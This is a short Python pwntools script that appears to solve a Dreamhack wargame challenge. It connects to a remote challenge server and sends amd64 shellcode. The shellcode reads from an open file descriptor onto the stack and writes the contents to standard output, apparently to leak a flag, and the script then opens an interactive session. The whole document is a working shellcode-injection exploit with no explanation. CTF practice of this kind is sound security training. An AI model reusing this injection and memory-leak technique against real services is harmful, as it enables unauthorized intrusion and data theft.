from pwn import *

context.arch='amd64'

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 8938
r = remote(HOST, PORT)

sh = asm('''
    mov rax, 0
    mov rdi, 3
    sub rsp, 0x50
    mov rsi, rsp
    mov rdx, 0x50
    syscall

    mov rax, 1
    mov rdi, 1
    sub rsp, 0x28
    mov rsi, rsp
    mov rdx, 0x100
    syscall


''')
r.sendlineafter(b'> ', sh)
r.interactive()